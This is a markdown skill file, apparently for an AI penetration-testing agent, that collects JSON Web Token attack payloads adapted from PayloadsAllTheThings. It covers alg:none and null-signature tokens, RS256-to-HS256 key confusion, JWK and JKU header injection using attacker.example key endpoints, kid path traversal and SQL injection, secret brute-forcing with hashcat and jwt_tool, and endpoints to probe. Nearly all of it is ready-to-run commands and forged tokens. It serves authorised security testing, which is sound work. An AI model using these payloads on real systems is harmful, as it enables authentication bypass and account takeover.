---
description: alg:none, key confusion (RS256→HS256), JWK/kid injection, weak secret brute-force
skill: jwt-testing
source: PayloadsAllTheThings — JSON Web Token
source_revision: 3ac27901c711bdf3f5b65a7b1d1820a1f65bd09a
source_license: MIT; see THIRD_PARTY_NOTICES.md
---

# JWT Attack Payloads

> Source: PayloadsAllTheThings — JSON Web Token

> The runtime image ships `jwt_tool` as a command (its own venv) and `hashcat`; run each line through
> `vigil assess kali exec --technique JWT …` (`agent/skills/jwt-testing/SKILL.md`).

## alg:none Bypass (CVE-2015-9235)

Change algorithm to `none` and remove the signature:

```
eyJhbGciOiJub25lIiwidHlwIjoiSldUIn0.eyJsb2dpbiI6ImFkbWluIn0.
```

Algorithm variants to try: `none`, `None`, `NONE`, `nOnE`

```bash
jwt_tool [JWT] -X a
```

## Key Confusion — RS256 to HS256 (CVE-2016-5431)

Server uses RS256 (asymmetric) but accepts HS256 (symmetric). Sign with the public key as the HMAC secret.

```bash
# 1. Get public key
openssl s_client -connect target.example:443 | openssl x509 -pubkey -noout > public.pem

# 2. Convert to hex
cat public.pem | xxd -p | tr -d "\\n"

# 3. Sign with public key as HMAC secret
jwt_tool [JWT] -X k -pk public.pem
```

## JWK Header Injection (CVE-2018-0114)

Embed attacker's public key in the `jwk` header, sign with corresponding private key:

```json
{
  "alg": "RS256",
  "typ": "JWT",
  "jwk": {
    "kty": "RSA",
    "e": "AQAB",
    "n": "<ATTACKER_PUBLIC_KEY_N>"
  }
}
```

```bash
jwt_tool [JWT] -X i
```

## JKU Header Injection

Replace `jku` URL with attacker-controlled JWKS endpoint:

```json
{
  "typ": "JWT",
  "alg": "RS256",
  "jku": "https://attacker.example/jwks.json",
  "kid": "attacker-key-id"
}
```

Host this JWKS on your server:

```json
{
  "keys": [{
    "kid": "attacker-key-id",
    "kty": "RSA",
    "e": "AQAB",
    "n": "<ATTACKER_PUBLIC_KEY_N>"
  }]
}
```

```bash
jwt_tool [JWT] -X s -ju http://attacker.example/jwks.json
```

## kid Injection

### Directory Traversal

```json
{"alg": "HS256", "typ": "JWT", "kid": "../../dev/null"}
```

Sign with empty string as secret.

```bash
jwt_tool [JWT] -I -hc kid -hv "../../dev/null" -S hs256 -p ""
jwt_tool [JWT] -I -hc kid -hv "/proc/sys/kernel/randomize_va_space" -S hs256 -p "2"
```

### SQL Injection via kid

```json
{"alg": "HS256", "typ": "JWT", "kid": "key1' UNION SELECT 'secretkey' -- "}
```

### Remote File via kid

```json
{"alg": "RS256", "typ": "JWT", "kid": "http://attacker.example/privKey.key"}
```

## Brute-Force Weak Secrets

```bash
# jwt_tool dictionary attack
jwt_tool [JWT] -d /path/to/wordlist.txt -C

# hashcat
hashcat -a 0 -m 16500 jwt.txt wordlist.txt
hashcat -a 0 -m 16500 jwt.txt passlist.txt -r /usr/share/hashcat/rules/best64.rule
hashcat -a 3 -m 16500 jwt.txt ?u?l?l?l?l?l?l?l -i --increment-min=6
```

Common weak secrets: `secret`, `password`, `your_jwt_secret`, `change_this_super_secret_random_string`

Wordlist: https://github.com/wallarm/jwt-secrets/blob/master/jwt.secrets.list

## Null Signature (CVE-2020-28042)

```
eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.
```

```bash
jwt_tool [JWT] -X n
```

## JWKS Endpoints to Probe

```
/.well-known/jwks.json
/jwks.json
/api/v1/keys
/oauth/jwks
/.well-known/openid-configuration
```
